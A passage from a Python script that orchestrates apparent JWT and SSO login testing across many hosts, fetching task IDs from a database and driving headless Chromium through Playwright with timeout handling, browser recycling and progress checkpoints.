            logger.info(f"Processing single host in noauth mode: {args.host}")
        elif args.login_mode.lower() == "manual" and args.host:
            # Direct host mode for manual login
            is_direct_host = True
            cursor = iter([args.host])
            logger.info(f"Processing direct host in manual mode: {args.host}")
        elif args.task_id:
            # Single task mode
            cursor = iter([args.task_id])
            logger.info(f"Processing single task: {args.task_id}")
        elif args.last_n_tasks:
            # Fetch last N tasks from sso-monitor with pagination
            logger.info(f"Fetching last {args.last_n_tasks} landscape analysis tasks from sso-monitor")
            
            from sso_monitor import SSOMonitor
            monitor = SSOMonitor(args.sso_server, args.sso_username, args.sso_password)
            
            try:
                collection = monitor.get_collection("landscape_analysis_tres")
                
                # Create cursor for streaming without loading all into memory
                logger.info(f"Fetching last {args.last_n_tasks} most recent landscape analysis tasks")
                
                db_cursor = collection.find(
                    {},
                    {"task_config.task_id": 1, "_id": 0}
                ).sort("_id", -1).limit(args.last_n_tasks)
                
                # Convert cursor to generator that extracts task_id
                def task_id_generator():
                    count = 0
                    for task in db_cursor:
                        task_id = task.get("task_config", {}).get("task_id")
                        if task_id:
                            count += 1
                            yield task_id
                    if count == 0:
                        logger.error("No landscape analysis tasks found in database")
                        raise ValueError("No landscape analysis tasks found")
                
                cursor = task_id_generator()
                logger.info(f"Successfully created cursor for landscape analysis tasks:")
                    
            except Exception as e:
                logger.error(f"Failed to fetch landscape analysis tasks: {e}")
                return
        
        if cursor is None:
            logger.error("No cursor available - this should not happen")
            return
        
        # Process each task with checkpointing for large task sets
        checkpoint_interval = 10  # Save progress every N tasks
        processed_count = 0
        task_idx = 0

        if args.login_mode == "noauth":
            # ------------------------------------------------------------------
            # Noauth batch path — reuse a single browser across many hosts,
            # recycling it every browser_recycle_interval hosts to limit memory.
            # ------------------------------------------------------------------
            noauth_browser_args = [
                "--disable-audio-output",
                "--disable-gpu",
                "--disable-dev-shm-usage",
                "--disable-extensions",
                "--disable-background-networking",
            ]
            recycle_interval = args.browser_recycle_interval
            current_browser = pw.chromium.launch(
                headless=args.headless, args=noauth_browser_args
            )
            hosts_since_recycle = 0

            try:
                for host in cursor:
                    task_idx += 1
                    logger.info(f"\n{'#'*60}")
                    logger.info(f"[noauth] Host {task_idx}: {host}")
                    logger.info(f"{'#'*60}\n")

                    try:
                        # Timeout is enforced by ContextWatchdog inside
                        # _process_noauth_crawl — it force-closes the browser
                        # context after MAX_SECONDS_PER_HOST seconds, which
                        # reliably unblocks Playwright's sync API (unlike
                        # SIGALRM which cannot interrupt greenlet bridges).
                        _process_noauth_crawl(
                            host, current_browser, logger,
                            crawl_steps=args.crawl_steps,
                        )
                        processed_count += 1
                    except HostCrawlTimeoutError as timeout_err:
                        logger.error(f"[noauth] TIMEOUT for {host}: {timeout_err}")
                        # Sentinel + progress log already written by _process_noauth_crawl
                        # Force browser recycle after timeout to clear any stuck state
                        logger.info("[noauth] Recycling browser after timeout")
                        try:
                            current_browser.close()
                        except Exception:
                            pass
                        current_browser = pw.chromium.launch(
                            headless=args.headless, args=noauth_browser_args
                        )
                        hosts_since_recycle = 0
                        logger.info("Continuing to next host...")
                    except Exception as e:
                        logger.error(f"[noauth] Unhandled error for {host}: {e}")
                        err_msg = str(e).lower()
                        if "browser has been closed" in err_msg or "target closed" in err_msg:
                            logger.info("[noauth] Browser crashed — relaunching")
                            try:
                                current_browser.close()
                            except Exception:
                                pass
                            current_browser = pw.chromium.launch(
                                headless=args.headless, args=noauth_browser_args
                            )
                            hosts_since_recycle = 0
                        logger.info("Continuing to next host...")

                    hosts_since_recycle += 1

                    # Recycle browser to prevent memory bloat
                    if hosts_since_recycle >= recycle_interval:
                        logger.info(
                            f"[noauth] Recycling browser after {hosts_since_recycle} hosts"
                        )
                        try:
                            current_browser.close()
                        except Exception:
                            pass
                        current_browser = pw.chromium.launch(
                            headless=args.headless, args=noauth_browser_args
                        )
                        hosts_since_recycle = 0

                    if processed_count % checkpoint_interval == 0 and processed_count > 0:
                        logger.info(f"\n{'*'*60}")
                        logger.info(f"CHECKPOINT: Processed {processed_count} hosts")
                        logger.info(f"{'*'*60}\n")
            finally:
                try:
                    current_browser.close()
                except Exception:
                    pass

        else:
            # ------------------------------------------------------------------
            # Existing automatic / manual path — unchanged behaviour
            # ------------------------------------------------------------------
            for task_id in cursor:
                task_idx += 1
                logger.info(f"\n{'#'*60}")
                logger.info(f"Task {task_idx}")
                logger.info(f"{'#'*60}\n")

                try:
                    # Create fresh playwright browser for each task (CRITICAL for greenlet safety)
                    task_browser = pw.chromium.launch(
                        headless=args.headless,
                        args=["--disable-audio-output"]
                    )

                    try:
                        # In direct host mode, pass the host directly
                        direct_host_param = task_id if is_direct_host else None

                        process_single_task(
                            task_id=task_id,
                            sso_server=args.sso_server,
                            sso_username=args.sso_username,
                            sso_password=args.sso_password,
                            idp_username=args.idp_username,
                            idp_password=args.idp_password,
                            browser=task_browser,
                            logger=logger,
                            reRunLoginTrace=args.rerun_login_trace,
                            login_mode=args.login_mode,
                            direct_host=direct_host_param
                        )
                    finally:
                        # Always close browser for this task
                        task_browser.close()

                    processed_count += 1

                    # Log progress checkpoint
                    if processed_count % checkpoint_interval == 0:
                        logger.info(f"\n{'*'*60}")
                        logger.info(f"CHECKPOINT: Processed {processed_count} tasks")
                        logger.info(f"{'*'*60}\n")

                except Exception as e:
                    logger.error(f"Error processing task {task_id}: {e}")
                    logger.info("Continuing to next task...")
                    continue
    
    logger.info("\n" + "="*60)
    logger.info(f"JWT testing completed - processed {processed_count} task(s)")
    logger.info("="*60)


if __name__ == "__main__":
    main()
